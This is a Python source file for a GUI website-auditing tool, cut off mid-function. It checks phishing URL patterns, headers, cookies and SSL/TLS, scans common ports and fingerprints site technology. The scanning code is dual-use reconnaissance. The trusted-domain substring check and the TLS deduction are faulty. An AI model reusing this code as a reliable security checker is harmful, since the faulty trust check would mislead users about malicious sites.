from tracking import log_usage, show_stats
#!/usr/bin/env python3
"""
VulnHunter Elite v3 - ADVANCED GUI
Complete implementation with all roadmap features
"""

import sys
import os
import threading
import subprocess
import re
import socket
import ssl
import concurrent.futures
import urllib.request
from pdf_exporter import PDFReportGenerator
from datetime import datetime
from urllib.parse import urlparse

import customtkinter as ctk
from tkinter import messagebox, filedialog, scrolledtext

# ============ CONSTANTS ============

KNOWN_SAFE_DOMAINS = [
    'google.com', 'youtube.com', 'facebook.com', 'instagram.com',
    'twitter.com', 'x.com', 'microsoft.com', 'apple.com',
    'amazon.com', 'netflix.com', 'linkedin.com', 'github.com',
    'wikipedia.org', 'reddit.com', 'paypal.com', 'ebay.com',
    'cloudflare.com', 'stackoverflow.com', 'mozilla.org'
]

KNOWN_PHISHING_PATTERNS = [
    r'paypa[0-9]l', r'g00gle', r'faceb00k', r'arnazon',
    r'micr0soft', r'netf1ix', r'secure-', r'verify-', r'login-',
    r'account-', r'update-', r'confirm-', r'-secure', r'-verify',
    r'-login', r'-update', r'free-', r'gift-', r'prize-', r'winner-'
]

SUSPICIOUS_TLDS = ['.tk', '.ml', '.ga', '.cf', '.gq', '.xyz', '.top', '.club', '.work']

DEFAULT_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1'
}

SECURITY_HEADERS = {
    'Strict-Transport-Security': {
        'name': 'HTTP Strict Transport Security (HSTS)',
        'impact': 'Without HSTS, attackers can perform SSL stripping attacks.',
        'severity': 'HIGH',
        'recommendation': 'Header always set Strict-Transport-Security "max-age=31536000; includeSubDomains; preload"',
        'fix_apache': 'Header always set Strict-Transport-Security "max-age=31536000; includeSubDomains; preload"',
        'fix_nginx': 'add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;',
        'owasp': 'A02:2021 – Cryptographic Failures',
        'mitre': 'T1557 - Adversary-in-the-Middle'
    },
    'Content-Security-Policy': {
        'name': 'Content Security Policy (CSP)',
        'impact': 'Without CSP, website is vulnerable to XSS attacks and data injection.',
        'severity': 'HIGH',
        'recommendation': 'Header set Content-Security-Policy "default-src \'self\'"',
        'fix_apache': 'Header set Content-Security-Policy "default-src \'self\'; script-src \'self\';"',
        'fix_nginx': 'add_header Content-Security-Policy "default-src \'self\'; script-src \'self\';" always;',
        'owasp': 'A03:2021 – Injection',
        'mitre': 'T1189 - Drive-by Compromise'
    },
    'X-Frame-Options': {
        'name': 'X-Frame-Options',
        'impact': 'Without X-Frame-Options, attackers can embed your site in malicious iframes (Clickjacking).',
        'severity': 'MEDIUM',
        'recommendation': 'Header always set X-Frame-Options "DENY"',
        'fix_apache': 'Header always set X-Frame-Options "DENY"',
        'fix_nginx': 'add_header X-Frame-Options "DENY" always;',
        'owasp': 'A01:2021 – Broken Access Control',
        'mitre': 'T1566.002 - Spearphishing Link'
    },
    'X-Content-Type-Options': {
        'name': 'X-Content-Type-Options',
        'impact': 'Browsers may MIME-sniff responses into executable content, leading to XSS.',
        'severity': 'MEDIUM',
        'recommendation': 'Header set X-Content-Type-Options "nosniff"',
        'fix_apache': 'Header set X-Content-Type-Options "nosniff"',
        'fix_nginx': 'add_header X-Content-Type-Options "nosniff" always;',
        'owasp': 'A03:2021 – Injection',
        'mitre': 'T1189 - Drive-by Compromise'
    },
    'Referrer-Policy': {
        'name': 'Referrer-Policy',
        'impact': 'Sensitive URL parameters may leak to third-party sites via referrer header.',
        'severity': 'LOW',
        'recommendation': 'Header set Referrer-Policy "strict-origin-when-cross-origin"',
        'fix_apache': 'Header set Referrer-Policy "strict-origin-when-cross-origin"',
        'fix_nginx': 'add_header Referrer-Policy "strict-origin-when-cross-origin" always;',
        'owasp': 'A01:2021 – Broken Access Control',
        'mitre': 'T1071 - Application Layer Protocol'
    },
    'Permissions-Policy': {
        'name': 'Permissions-Policy',
        'impact': 'Browser features like camera, microphone may be abused by malicious scripts.',
        'severity': 'MEDIUM',
        'recommendation': 'Header set Permissions-Policy "camera=(), microphone=(), geolocation=()"',
        'fix_apache': 'Header set Permissions-Policy "camera=(), microphone=(), geolocation=()"',
        'fix_nginx': 'add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;',
        'owasp': 'A05:2021 – Security Misconfiguration',
        'mitre': 'T1123 - Audio Capture'
    }
}

PORT_SERVICES = {
    21: ('FTP', 'MEDIUM', 'Use SFTP instead. Disable anonymous FTP.'),
    22: ('SSH', 'MEDIUM', 'Use key-based auth. Disable root login.'),
    23: ('Telnet', 'CRITICAL', 'Telnet is insecure! Disable immediately. Use SSH.'),
    25: ('SMTP', 'MEDIUM', 'Ensure SPF/DKIM/DMARC. Use TLS.'),
    53: ('DNS', 'LOW', 'Ensure DNSSEC enabled.'),
    80: ('HTTP', 'MEDIUM', 'Redirect to HTTPS. Use HSTS.'),
    110: ('POP3', 'MEDIUM', 'Use POP3S (995) instead.'),
    143: ('IMAP', 'MEDIUM', 'Use IMAPS (993) instead.'),
    443: ('HTTPS', 'LOW', 'Ensure TLS 1.2+ only.'),
    445: ('SMB', 'HIGH', 'SMB exposed! Restrict to VPN.'),
    3306: ('MySQL', 'CRITICAL', 'Database exposed! Firewall immediately.'),
    3389: ('RDP', 'HIGH', 'RDP exposed! Use VPN. Enable NLA.'),
    5432: ('PostgreSQL', 'CRITICAL', 'PostgreSQL exposed! Firewall.'),
    8080: ('HTTP-Alt', 'MEDIUM', 'Ensure not admin panel.'),
    8443: ('HTTPS-Alt', 'LOW', 'Ensure proper TLS config.')
}

TLS_VERSIONS = {'TLSv1_3': 100, 'TLSv1_2': 80, 'TLSv1_1': 40, 'TLSv1': 20}

SCORING_WEIGHTS = {'ssl': 20, 'headers': 20, 'cookies': 15, 'ports': 15, 'server_exposure': 10, 'technology': 10, 'tls': 10}

COLORS = {'green': '#2ecc71', 'red': '#e74c3c', 'orange': '#f39c12', 'blue': '#3498db', 'purple': '#9b59b6'}


# ============ BACKEND FUNCTIONS ============

def normalize_url(url):
    url = url.strip()
    if not url.startswith(('http://', 'https://')):
        url = 'https://' + url
    parsed = urlparse(url)
    return url, parsed.netloc

def is_known_safe_domain(domain):
    clean = domain.replace("www.", "").lower()
    for safe in KNOWN_SAFE_DOMAINS:
        if safe in clean or clean.endswith(safe):
            return True
    return False

def has_phishing_patterns(url):
    url_lower = url.lower()
    found = []
    for pattern in KNOWN_PHISHING_PATTERNS:
        if re.search(pattern, url_lower):
            found.append(pattern)
    return found

def has_suspicious_tld(domain):
    clean = domain.lower()
    for tld in SUSPICIOUS_TLDS:
        if clean.endswith(tld):
            return tld
    return None

def get_domain_age(domain):
    try:
        clean_domain = domain.replace("www.", "")
        result = subprocess.run(['whois', clean_domain], capture_output=True, text=True, timeout=10)
        output = result.stdout
        patterns = [r'Creation Date:\s*(\d{4}-\d{2}-\d{2})', r'created:\s*(\d{4}-\d{2}-\d{2})']
        for pattern in patterns:
            match = re.search(pattern, output)
            if match:
                date_str = match.group(1)[:10]
                creation_date = datetime.strptime(date_str, '%Y-%m-%d')
                age_days = (datetime.now() - creation_date).days
                age_years = age_days // 365
                return {'age_years': age_years, 'creation_date': date_str}
        return None
    except:
        return None

def get_ssl_info(hostname):
    hostnames_to_try = [hostname]
    if hostname.startswith('www.'):
        hostnames_to_try.append(hostname[4:])
    else:
        hostnames_to_try.append('www.' + hostname)
    
    last_error = None
    for host in hostnames_to_try:
        try:
            context = ssl.create_default_context()
            with socket.create_connection((host, 443), timeout=5) as sock:
                with context.wrap_socket(sock, server_hostname=host) as ssock:
                    cert = ssock.getpeercert()
                    version = ssock.version()
                    issuer = dict(x[0] for x in cert.get('issuer', []))
                    subject = dict(x[0] for x in cert.get('subject', []))
                    not_after = cert.get('notAfter')
                    not_before = cert.get('notBefore')
                    is_self_signed = issuer == subject
                    expiry_date = datetime.strptime(not_after, '%b %d %H:%M:%S %Y %Z')
                    days_until_expiry = (expiry_date - datetime.now()).days
                    return {
                        'valid': True, 'version': version,
                        'is_self_signed': is_self_signed,
                        'days_until_expiry': days_until_expiry,
                        'expiry_date': not_after,
                        'start_date': not_before,
                        'issuer': issuer.get('organizationName', 'Unknown'),
                        'subject': subject.get('commonName', 'Unknown'),
                        'serial_number': cert.get('serialNumber', 'Unknown')
                    }
        except Exception as e:
            last_error = e
            continue
    
    return {'valid': False, 'error': str(last_error)}

def check_headers(url):
    try:
        req = urllib.request.Request(url, method='HEAD', headers=DEFAULT_HEADERS)
        response = urllib.request.urlopen(req, timeout=10)
        headers = dict(response.headers)
        return headers
    except:
        try:
            req = urllib.request.Request(url, headers=DEFAULT_HEADERS)
            response = urllib.request.urlopen(req, timeout=10)
            headers = dict(response.headers)
            return headers
        except Exception as e:
            return {}

def check_cookies(url):
    try:
        req = urllib.request.Request(url, headers=DEFAULT_HEADERS)
        response = urllib.request.urlopen(req, timeout=10)
        set_cookie = response.headers.get('Set-Cookie')
        cookies = [set_cookie] if set_cookie else []
        
        if cookies:
            total_flags = 0
            present_flags = 0
            for cookie in cookies:
                present_flags += sum(['Secure' in cookie, 'HttpOnly' in cookie, 'SameSite' in cookie])
                total_flags += 3
            
            percentage = (present_flags / total_flags) * 100 if total_flags > 0 else 0
            
            if percentage >= 80:
                return {'status': 'STRONG', 'color': 'green', 'detail': 'Well protected', 'score': 15}
            elif percentage >= 60:
                return {'status': 'MODERATE', 'color': 'orange', 'detail': 'Mostly protected', 'score': 10}
            else:
                return {'status': 'WEAK', 'color': 'red', 'detail': 'Poor protection', 'score': 5}
        else:
            return {'status': 'NONE', 'color': 'green', 'detail': 'No cookies found', 'score': 15}
    except:
        return {'status': 'ERROR', 'color': 'red', 'detail': 'Could not check', 'score': 5}

def scan_single_port(domain, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(2)
        result = sock.connect_ex((domain, port))
        sock.close()
        return port, result == 0
    except:
        return port, False

def scan_ports(domain):
    common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 5432, 8080, 8443]
    open_ports = []
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=15) as executor:
        futures = {executor.submit(scan_single_port, domain, port): port for port in common_ports}
        for future in concurrent.futures.as_completed(futures):
            port, is_open = future.result()
            if is_open:
                open_ports.append(port)
    
    return sorted(open_ports)

def detect_tech_from_html(html, headers):
    tech = {}
    header_str = str(headers).lower()
    html_lower = html.lower()
    
    # Server
    server = headers.get('Server', '')
    if 'apache' in server.lower():
        match = re.search(r'Apache[/\s]([\d.]+)', server, re.I)
        tech['Server'] = f"Apache {match.group(1) if match else ''}"
    elif 'nginx' in server.lower():
        match = re.search(r'nginx[/\s]([\d.]+)', server, re.I)
        tech['Server'] = f"Nginx {match.group(1) if match else ''}"
    
    # Language
    powered = headers.get('X-Powered-By', '')
    if 'php' in powered.lower():
        tech['Language'] = 'PHP'
    elif 'asp.net' in powered.lower():
        tech['Language'] = 'ASP.NET'
    
    # CMS
    if 'wp-content' in html_lower or 'wordpress' in html_lower:
        tech['CMS'] = 'WordPress'
    elif 'joomla' in html_lower:
        tech['CMS'] = 'Joomla'
    elif 'drupal' in html_lower:
        tech['CMS'] = 'Drupal'
    
    # Framework
    if 'react' in html_lower:
        tech['Framework'] = 'React'
    elif 'angular' in html_lower or 'ng-app' in html_lower:
        tech['Framework'] = 'Angular'
    elif 'vue' in html_lower:
        tech['Framework'] = 'Vue.js'
    
    # CDN
    if 'cloudflare' in header_str:
        tech['CDN'] = 'Cloudflare'
    elif 'akamai' in header_str:
        tech['CDN'] = 'Akamai'
    
    # Hosting
    if 'amazon' in header_str or 'aws' in header_str:
        tech['Hosting'] = 'AWS'
    elif 'google' in header_str:
        tech['Hosting'] = 'Google Cloud'
    
    return tech


# ============ MAIN GUI CLASS ============

class SecureBrowserAuditorAdvanced(ctk.CTk):
    def __init__(self):
        super().__init__()
        
        ctk.set_appearance_mode("dark")
        ctk.set_default_color_theme("blue")
        
        self.title("VulnHunter Elite v3 - ADVANCED PROFESSIONAL")
        self.geometry("1200x850")
        self.minsize(1100, 750)
        
        self.colors = COLORS
        self.scan_results = {}
        
        self.create_widgets()
    
    def create_widgets(self):
        # Main container
        main = ctk.CTkFrame(self, fg_color="transparent")
        main.pack(fill="both", expand=True, padx=15, pady=15)
        
        # === HEADER ===
        header = ctk.CTkFrame(main, fg_color="#1a1a2e", corner_radius=15)
        header.pack(fill="x", pady=(0, 10))
        
        ctk.CTkLabel(header, text="🔒 SECURE BROWSER AUDITOR", 
                    font=("Consolas", 28, "bold"), text_color="#00d4ff").pack(pady=(15, 5))
        ctk.CTkLabel(header, text="Advanced Website Safety Analysis Tool - Professional Edition", 
                    font=("Consolas", 12), text_color="gray").pack(pady=(0, 15))
        
        # === INPUT SECTION ===
        input_frame = ctk.CTkFrame(main, fg_color="#16213e", corner_radius=10)
        input_frame.pack(fill="x", pady=10)
        
        ctk.CTkLabel(input_frame, text="🎯 Target Website URL:", 
                    font=("Consolas", 12, "bold")).pack(anchor="w", padx=15, pady=(10, 5))
        
        input_row = ctk.CTkFrame(input_frame, fg_color="transparent")
        input_row.pack(fill="x", padx=15, pady=(0, 10))
        
        self.url_entry = ctk.CTkEntry(input_row, placeholder_text="https://www.example.com",
                                     font=("Consolas", 12), height=40, corner_radius=8)
        self.url_entry.pack(side="left", fill="x", expand=True, padx=(0, 10))
        self.url_entry.insert(0, "https://www.google.com")
        
        self.scan_btn = ctk.CTkButton(input_row, text="▶ START DEEP SCAN", 
                                     font=("Consolas", 12, "bold"), height=40,
                                     fg_color="#00d4ff", hover_color="#0099cc",
                                     text_color="black", command=self.start_scan)
        self.scan_btn.pack(side="left", padx=5)
        
        self.clear_btn = ctk.CTkButton(input_row, text="🗑 CLEAR", 
                                      font=("Consolas", 11), height=40,
                                      fg_color="#e74c3c", hover_color="#c0392b",
                                      command=self.clear_all)
        self.clear_btn.pack(side="left", padx=5)
        
        self.export_btn = ctk.CTkButton(input_row, text="📄 EXPORT PDF", 
                                       font=("Consolas", 11), height=40,
                                       fg_color="#9b59b6", hover_color="#8e44ad",
                                       command=self.export_pdf, state="disabled")
        self.export_btn.pack(side="left", padx=5)
        
        # === PROGRESS ===
        prog_frame = ctk.CTkFrame(main, fg_color="transparent")
        prog_frame.pack(fill="x", pady=5)
        
        self.progress_label = ctk.CTkLabel(prog_frame, text="Ready to scan", 
                                          font=("Consolas", 10), text_color="gray")
        self.progress_label.pack(anchor="w")
        
        self.progress_bar = ctk.CTkProgressBar(prog_frame, height=20, corner_radius=10,
                                                progress_color="#00d4ff", mode="determinate")
        self.progress_bar.pack(fill="x")
        self.progress_bar.set(0)
        
        # === NOTEBOOK TABS ===
        self.tabview = ctk.CTkTabview(main, corner_radius=15, 
                                     segmented_button_fg_color="#16213e",
                                     segmented_button_selected_color="#00d4ff",
                                     segmented_button_selected_hover_color="#0099cc",
                                     segmented_button_unselected_hover_color="#1a1a2e",
                                     text_color="white")
        self.tabview.pack(fill="both", expand=True, pady=10)
        
        # Create all tabs
        self.tab_overview = self.tabview.add("📊 OVERVIEW")
        self.tab_url = self.tabview.add("🔗 URL ANALYSIS")
        self.tab_headers = self.tabview.add("🛡️ HEADERS")
        self.tab_cookies = self.tabview.add("🍪 COOKIES")
        self.tab_ssl = self.tabview.add("🔐 SSL/TLS")
        self.tab_ports = self.tabview.add("🚪 PORTS")
        self.tab_tech = self.tabview.add("💻 TECHNOLOGY")
        self.tab_ai = self.tabview.add("🤖 AI ADVISOR")
        
        # === STATUS BAR ===
        self.status = ctk.CTkLabel(self, text="Ready", font=("Consolas", 10),
                                  anchor="w", fg_color="#0f0f23", text_color="gray", height=25)
        self.status.pack(side="bottom", fill="x", padx=15, pady=5)
    
    def update_progress(self, value, text=""):
        self.after(0, lambda: self._set_progress(value, text))
    
    def _set_progress(self, value, text):
        self.progress_bar.set(value / 100)
        self.progress_label.configure(text=text if text else f"Scanning... {value}%")
        if value >= 100:
            self.progress_label.configure(text="✅ Scan Complete!")
    
    def clear_all(self):
        for tab in [self.tab_overview, self.tab_url, self.tab_headers, 
                   self.tab_cookies, self.tab_ssl, self.tab_ports, 
                   self.tab_tech, self.tab_ai]:
            for w in tab.winfo_children():
                w.destroy()
        
        self.progress_bar.set(0)
        self.progress_label.configure(text="Ready to scan")
        self.status.configure(text="Ready")
        self.scan_results = {}
    
    def start_scan(self):
        log_usage(self.url_entry.get())
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showwarning("Warning", "Please enter a URL!")
            return
        
        if not url.startswith('http'):
            url = 'https://' + url
            self.url_entry.delete(0, "end")
            self.url_entry.insert(0, url)
        
        self.scan_btn.configure(state="disabled", text="⏳ Scanning...")
        self.clear_all()
        
        thread = threading.Thread(target=self.run_deep_scan, args=(url,))
        thread.daemon = True
        thread.start()
    
    def run_deep_scan(self, url):
        try:
            domain = url.replace('https://', '').replace('http://', '').split('/')[0]
            is_known_safe = is_known_safe_domain(domain)
            
            # 1. URL Analysis
            self.update_progress(5, "🔍 Analyzing URL...")
            url_analysis = self._analyze_url(url, domain, is_known_safe)
            
            # 2. Domain Age
            self.update_progress(15, "📅 Checking domain age...")
            age_info = get_domain_age(domain)
            
            # 3. Headers
            self.update_progress(25, "🛡️ Analyzing security headers...")
            headers = check_headers(url)
            header_results = self._analyze_headers(headers)
            
            # 4. Cookies
            self.update_progress(35, "🍪 Checking cookie security...")
            cookie_results = check_cookies(url)
            
            # 5. SSL
            self.update_progress(45, "🔐 Inspecting SSL certificate...")
            ssl_info = get_ssl_info(domain) if url.startswith('https') else {'valid': False, 'error': 'No HTTPS'}
            
            # 6. TLS
            self.update_progress(55, "🔒 Analyzing TLS configuration...")
            tls_info = self._analyze_tls(domain)
            
            # 7. Ports
            self.update_progress(70, "🚪 Scanning ports...")
            open_ports = scan_ports(domain)
            port_results = self._analyze_ports(open_ports)
            
            # 8. Technology
            self.update_progress(80, "💻 Fingerprinting technology...")
            try:
                req = urllib.request.Request(url, headers=DEFAULT_HEADERS)
                response = urllib.request.urlopen(req, timeout=10)
                html = response.read().decode('utf-8', errors='ignore')
                tech = detect_tech_from_html(html, headers)
            except:
                tech = {}
            
            # 9. Score
            self.update_progress(90, "📊 Calculating security score...")
            score_data = self._calculate_score(url_analysis, header_results, cookie_results, 
                                              ssl_info, tls_info, port_results, tech)
            
            # Store results
            self.scan_results = {
                'url': url, 'domain': domain, 'url_analysis': url_analysis,
                'age_info': age_info, 'headers': headers, 
                'header_results': header_results, 'cookies': cookie_results,
                'ssl': ssl_info, 'tls': tls_info, 'ports': port_results,
                'tech': tech, 'score': score_data
            }
            
            self.update_progress(100)
            self.after(0, self.display_all_results)
            self.after(0, lambda: self.export_btn.configure(state="normal"))
            
        except Exception as e:
            self.after(0, lambda: messagebox.showerror("Error", f"Scan failed: {str(e)}"))
            self.update_progress(0, f"❌ Error: {str(e)}")
        
        finally:
            self.after(0, lambda: self.scan_btn.configure(state="normal", text="▶ START DEEP SCAN"))
            self.after(0, lambda: self.status.configure(text="Ready"))
    
    def _analyze_url(self, url, domain, is_known_safe):
        results = []
        
        if is_known_safe:
            results.append({
                'check': 'URL Address', 'status': 'TRUSTED', 'color': 'green',
                'detail': 'Well-known legitimate website', 'icon': '✅'
            })
        else:
            patterns = has_phishing_patterns(url)
            tld = has_suspicious_tld(domain)
            
            if patterns:
                results.append({
                    'check': 'URL Address', 'status': 'SUSPICIOUS', 'color': 'red',
                    'detail': f'Phishing patterns detected: {", ".join(patterns)}', 'icon': '⚠️'
                })
            elif tld:
                results.append({
                    'check': 'URL Address', 'status': 'SUSPICIOUS', 'color': 'red',
                    'detail': f'Suspicious TLD: {tld}', 'icon': '⚠️'
                })
            elif not url.startswith('https'):
                results.append({
                    'check': 'URL Address', 'status': 'UNSAFE', 'color': 'red',
                    'detail': 'No HTTPS encryption', 'icon': '❌'
                })
            else:
                results.append({
                    'check': 'URL Address', 'status': 'OK', 'color': 'green',
                    'detail': 'Address looks normal', 'icon': '✅'
                })
        
        return results
    
    def _analyze_headers(self, headers):
        findings = []
        score = 0
        
        for header_name, info in SECURITY_HEADERS.items():
            present = False
            actual_value = None
            
            for key, value in headers.items():
                if key.lower() == header_name.lower():
                    present = True
                    actual_value = value
                    break
            
            if present:
                score += 10
                findings.append({
                    'name': info['name'], 'status': 'PASS', 'color': 'green',
                    'value': actual_value, 'severity': 'INFO', 'impact': '',
                    'recommendation': '', 'owasp': '', 'mitre': ''
                })
            else:
                findings.append({
                    'name': info['name'], 'status': 'MISSING', 'color': 'red',
                    'value': 'Missing', 'severity': info['severity'],
                    'impact': info['impact'], 'recommendation': info['recommendation'],
                    'owasp': info['owasp'], 'mitre': info['mitre'],
                    'fix_apache': info['fix_apache'], 'fix_nginx': info['fix_nginx']
                })
        
        return {'findings': findings, 'score': score, 'max': len(SECURITY_HEADERS) * 10}
    
    def _analyze_tls(self, domain):
        versions = {'TLSv1_3': False, 'TLSv1_2': False, 'TLSv1_1': False, 'TLSv1': False}
        display_names = {'TLSv1_3': 'TLSv1.3', 'TLSv1_2': 'TLSv1.2', 'TLSv1_1': 'TLSv1.1', 'TLSv1': 'TLSv1.0'}
        
        for v_name, v_enum in [(k, getattr(ssl.TLSVersion, k)) for k in versions.keys()]:
            try:
                ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                ctx.minimum_version = v_enum
                ctx.maximum_version = v_enum
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                with socket.create_connection((domain, 443), timeout=3) as s:
                    with ctx.wrap_socket(s, server_hostname=domain) as ss:
                        versions[v_name] = True
            except:
                pass
        
        best = None
        for v in ['TLSv1_3', 'TLSv1_2', 'TLSv1_1', 'TLSv1']:
            if versions[v]:
                best = v
                break
        
        return {'versions': versions, 'best': best, 'score': TLS_VERSIONS.get(best, 0)}
    
    def _analyze_ports(self, open_ports):
        results = []
        for port in open_ports:
            if port in PORT_SERVICES:
                service, risk, rec = PORT_SERVICES[port]
                results.append({
                    'port': port, 'service': service, 'risk': risk,
                    'recommendation': rec
                })
        return results
    
    def _calculate_score(self, url_analysis, headers, cookies, ssl_info, tls, ports, tech):
        score = 100
        deductions = []
        
        # URL deductions
        for item in url_analysis:
            if item['status'] in ['SUSPICIOUS', 'UNSAFE']:
                score -= 15
                deductions.append(f"URL {item['status']}: -15")
        
        # Header deductions
        for f in headers['findings']:
            if f['status'] == 'MISSING':
                if f['severity'] == 'HIGH':
                    score -= 10
                    deductions.append(f"Missing {f['name']}: -10")
                elif f['severity'] == 'MEDIUM':
                    score -= 5
                    deductions.append(f"Missing {f['name']}: -5")
        
        # Cookie deductions
        if cookies['status'] == 'WEAK':
            score -= 10
            deductions.append("Cookie Security Weak: -10")
        
        # SSL deductions
        if not ssl_info.get('valid'):
            score -= 20
            deductions.append("SSL Invalid: -20")
        elif ssl_info.get('is_self_signed'):
            score -= 15
            deductions.append("Self-signed cert: -15")
        elif ssl_info.get('days_until_expiry', 0) < 30:
            score -= 10
            deductions.append("SSL expiring soon: -10")
        
        # TLS deductions
        if tls['best'] in ['TLSv1.0', 'TLSv1.1']:
            score -= 15
            deductions.append(f"Weak TLS {tls['best']}: -15")
        
        # Port deductions
        for p in ports:
            if p['risk'] == 'CRITICAL':
                score -= 15
                deductions.append(f"Critical port {p['port']}: -15")
            elif p['risk'] == 'HIGH':
                score -= 10
                deductions.append(f"High risk port {p['port']}: -10")
        
        score = max(0, score)
        
        # Grade
        if score >= 90: grade = 'A+'
        elif score >= 85: grade = 'A'
        elif score >= 80: grade = 'A-'
        elif score >= 75: grade = 'B+'
        elif score >= 70: grade = 'B'
        elif score >= 65: grade = 'B-'
        elif score >= 60: grade = 'C+'
        elif score >= 55: grade = 'C'
        elif score >= 50: grade = 'C-'
        elif score >= 40: grade = 'D'
        else: grade = 'F'
        
        # Risk level
        if score >= 80: risk = 'LOW'
        elif score >= 60: risk = 'MEDIUM'
        elif score >= 40: risk = 'HIGH'
        else: risk = 'CRITICAL'
        
        return {
            'score': score, 'grade': grade, 'risk': risk,
            'deductions': deductions
        }
    
    def export_pdf(self):
        if not self.scan_results:
            messagebox.showwarning("Warning", "No scan results to export!")
            return
        
        filepath = filedialog.asksaveasfilename(
            defaultextension=".pdf",
            filetypes=[("PDF files", "*.pdf"), ("All files", "*.*")]
        )
        
        if filepath:
            try:
                generator = PDFReportGenerator(self.scan_results)
                generator.generate(filepath)
                messagebox.showinfo("Success", f"PDF Report saved to:\n{filepath}")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to generate PDF: {str(e)}")
    
    def display_all_results(self):
        r = self.scan_results
        
        # === OVERVIEW TAB ===
        self._build_overview(r)
        
        # === URL ANALYSIS TAB ===
        self._build_url_tab(r)
        
        # === HEADERS TAB ===
        self._build_headers_tab(r)
        
        # === COOKIES TAB ===
        self._build_cookies_tab(r)
        
        # === SSL/TLS TAB ===
        self._build_ssl_tab(r)
        
        # === PORTS TAB ===
        self._build_ports_tab(r)
        
        # === TECH TAB ===
        self._build_tech_tab(r)
        
        # === AI ADVISOR TAB ===
        self._build_ai_tab(r)
    
    def _build_overview(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_overview, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        score = r['score']
        color = self.colors['green'] if score['score'] >= 80 else self.colors['orange'] if score['score'] >= 60 else self.colors['red']
        
        # Score Card
        card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=15)
        card.pack(fill="x", pady=10)
        
        ctk.CTkLabel(card, text=f"{score['score']}", font=("Consolas", 64, "bold"),
                    text_color=color).pack(pady=(20, 5))
        ctk.CTkLabel(card, text=f"Grade: {score['grade']} | Risk: {score['risk']}",
                    font=("Consolas", 18, "bold"), text_color=color).pack()
        
        bar = ctk.CTkProgressBar(card, height=25, corner_radius=12, progress_color=color)
        bar.pack(fill="x", padx=50, pady=15)
        bar.set(score['score'] / 100)
        
        # URL Summary
        if r['url_analysis']:
            ctk.CTkLabel(frame, text="🔗 URL Analysis", font=("Consolas", 14, "bold"),
                        text_color="#00d4ff").pack(anchor="w", pady=(20, 10))
            
            for item in r['url_analysis']:
                row = ctk.CTkFrame(frame, fg_color="#1a1a2e", corner_radius=8)
                row.pack(fill="x", pady=3)
                
                ctk.CTkLabel(row, text=item['icon'], font=("Consolas", 14)).pack(side="left", padx=10)
                ctk.CTkLabel(row, text=item['check'], font=("Consolas", 11, "bold"),
                            width=150, anchor="w").pack(side="left", padx=5)
                ctk.CTkLabel(row, text=item['status'], font=("Consolas", 11, "bold"),
                            text_color=self.colors.get(item['color'], 'gray'),
                            width=120, anchor="w").pack(side="left", padx=5)
                ctk.CTkLabel(row, text=item['detail'], font=("Consolas", 10),
                            text_color="gray", wraplength=500).pack(side="left", padx=10)
        
        # Deductions
        if score['deductions']:
            ctk.CTkLabel(frame, text="📉 Score Deductions", font=("Consolas", 14, "bold"),
                        text_color="#e74c3c").pack(anchor="w", pady=(20, 10))
            
            for d in score['deductions']:
                ctk.CTkLabel(frame, text=f"  • {d}", font=("Consolas", 10),
                            text_color="gray").pack(anchor="w", padx=20)
    
    def _build_url_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_url, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        # URL Info
        info = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=10)
        info.pack(fill="x", pady=10)
        
        ctk.CTkLabel(info, text="🔗 URL Information", font=("Consolas", 16, "bold"),
                    text_color="#00d4ff").pack(anchor="w", padx=15, pady=(15, 10))
        
        items = [
            ("Target URL", r['url']),
            ("Domain", r['domain']),
            ("Protocol", "HTTPS" if r['url'].startswith('https') else "HTTP"),
            ("Known Safe", "Yes" if is_known_safe_domain(r['domain']) else "No"),
        ]
        
        for label, value in items:
            row = ctk.CTkFrame(info, fg_color="transparent")
            row.pack(fill="x", padx=15, pady=3)
            ctk.CTkLabel(row, text=f"{label}:", font=("Consolas", 11, "bold"),
                        width=150, anchor="w").pack(side="left")
            ctk.CTkLabel(row, text=value, font=("Consolas", 11)).pack(side="left")
        
        # Domain Age
        if r['age_info']:
            ctk.CTkLabel(info, text=f"\nDomain Age: {r['age_info']['age_years']} years", 
                        font=("Consolas", 11), text_color="#2ecc71").pack(anchor="w", padx=15)
            ctk.CTkLabel(info, text=f"Created: {r['age_info']['creation_date']}", 
                        font=("Consolas", 10), text_color="gray").pack(anchor="w", padx=15, pady=(0, 15))
        else:
            ctk.CTkLabel(info, text="\nDomain Age: Could not determine", 
                        font=("Consolas", 11), text_color="#f39c12").pack(anchor="w", padx=15, pady=(0, 15))
        
        # Security Analysis
        ctk.CTkLabel(frame, text="🔍 Security Analysis", font=("Consolas", 16, "bold"),
                    text_color="#00d4ff").pack(anchor="w", pady=(20, 10))
        
        for item in r['url_analysis']:
            card = ctk.CTkFrame(frame, fg_color="#1a1a2e", corner_radius=10)
            card.pack(fill="x", pady=5)
            
            header = ctk.CTkFrame(card, fg_color="transparent")
            header.pack(fill="x", padx=15, pady=10)
            
            ctk.CTkLabel(header, text=item['icon'], font=("Consolas", 20)).pack(side="left", padx=(0, 10))
            ctk.CTkLabel(header, text=item['check'], font=("Consolas", 13, "bold")).pack(side="left")
            
            status = ctk.CTkLabel(header, text=item['status'], font=("Consolas", 13, "bold"),
                                 text_color=self.colors.get(item['color'], 'gray'))
            status.pack(side="right")
            
            ctk.CTkLabel(card, text=item['detail'], font=("Consolas", 10),
